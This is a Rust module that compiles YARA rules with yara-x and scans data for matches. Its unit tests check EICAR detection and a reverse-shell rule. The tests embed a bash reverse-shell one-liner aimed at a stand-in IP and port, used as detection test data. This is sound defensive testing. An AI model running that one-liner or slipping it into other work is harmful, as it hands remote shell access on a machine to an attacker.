//! YARA rule support, backed by `yara-x`.

use std::path::{Path, PathBuf};

use walkdir::WalkDir;

#[derive(Debug, thiserror::Error)]
pub enum YaraError {
    #[error("cannot read YARA rules: {0}")]
    Io(#[from] std::io::Error),
    #[error("cannot walk rules directory: {0}")]
    Walk(#[from] walkdir::Error),
    #[error("{path}: {message}")]
    Compile { path: PathBuf, message: String },
}

/// A compiled set of YARA rules.
pub struct YaraRules {
    rules: yara_x::Rules,
    count: usize,
}

impl YaraRules {
    /// Compile every `.yar` / `.yara` file under `dir` (or a single file).
    pub fn load(dir: &Path) -> Result<Self, YaraError> {
        let mut compiler = yara_x::Compiler::new();
        // Sort for deterministic compilation order and error reporting.
        for entry in WalkDir::new(dir).sort_by_file_name() {
            let entry = entry?;
            let is_rule_file = entry
                .path()
                .extension()
                .is_some_and(|ext| ext == "yar" || ext == "yara");
            if entry.file_type().is_file() && is_rule_file {
                add_source(
                    &mut compiler,
                    &std::fs::read_to_string(entry.path())?,
                    entry.path(),
                )?;
            }
        }
        Ok(Self::build(compiler))
    }

    pub fn from_source(source: &str) -> Result<Self, YaraError> {
        let mut compiler = yara_x::Compiler::new();
        add_source(&mut compiler, source, Path::new("<source>"))?;
        Ok(Self::build(compiler))
    }

    fn build(compiler: yara_x::Compiler) -> Self {
        let rules = compiler.build();
        let count = rules.iter().len();
        Self { rules, count }
    }

    pub fn rule_count(&self) -> usize {
        self.count
    }

    /// Identifier of the first rule matching `data`, if any. A scan that
    /// fails (e.g. times out) is reported as an error rather than as clean.
    pub fn match_data(&self, data: &[u8]) -> Result<Option<String>, yara_x::ScanError> {
        let mut scanner = yara_x::Scanner::new(&self.rules);
        let results = scanner.scan(data)?;
        let first = results.matching_rules().next();
        Ok(first.map(|rule| rule.identifier().to_owned()))
    }
}

fn add_source(compiler: &mut yara_x::Compiler, source: &str, path: &Path) -> Result<(), YaraError> {
    compiler
        .add_source(source)
        .map(|_| ())
        .map_err(|e| YaraError::Compile {
            path: path.to_path_buf(),
            message: e.to_string(),
        })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn bundled() -> YaraRules {
        YaraRules::load(&Path::new(env!("CARGO_MANIFEST_DIR")).join("../../rules")).unwrap()
    }

    #[test]
    fn bundled_rules_compile_and_match() {
        let rules = bundled();
        assert_eq!(rules.rule_count(), 2);
        assert_eq!(
            rules
                .match_data(&crate::scanner::tests::eicar())
                .unwrap()
                .as_deref(),
            Some("EICAR_Test_File")
        );
        let script = b"#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.7/4444 0>&1\n";
        assert_eq!(
            rules.match_data(script).unwrap().as_deref(),
            Some("Linux_Script_Reverse_Shell")
        );
    }

    #[test]
    fn reverse_shell_rule_ignores_documentation_and_normal_scripts() {
        let rules = bundled();
        let doc = b"Attackers often run `bash -i >& /dev/tcp/203.0.113.7/4444 0>&1`.\n";
        assert_eq!(rules.match_data(doc).unwrap(), None);
        let script = b"#!/bin/bash\nset -e\ncurl -fsS https://example.com > /dev/null\n";
        assert_eq!(rules.match_data(script).unwrap(), None);
    }

    #[test]
    fn compile_errors_name_the_file() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("broken.yar"),
            "rule x { condition: nonsense }",
        )
        .unwrap();
        let Err(YaraError::Compile { path, .. }) = YaraRules::load(dir.path()) else {
            panic!("expected a compile error");
        };
        assert!(path.ends_with("broken.yar"));
    }
}
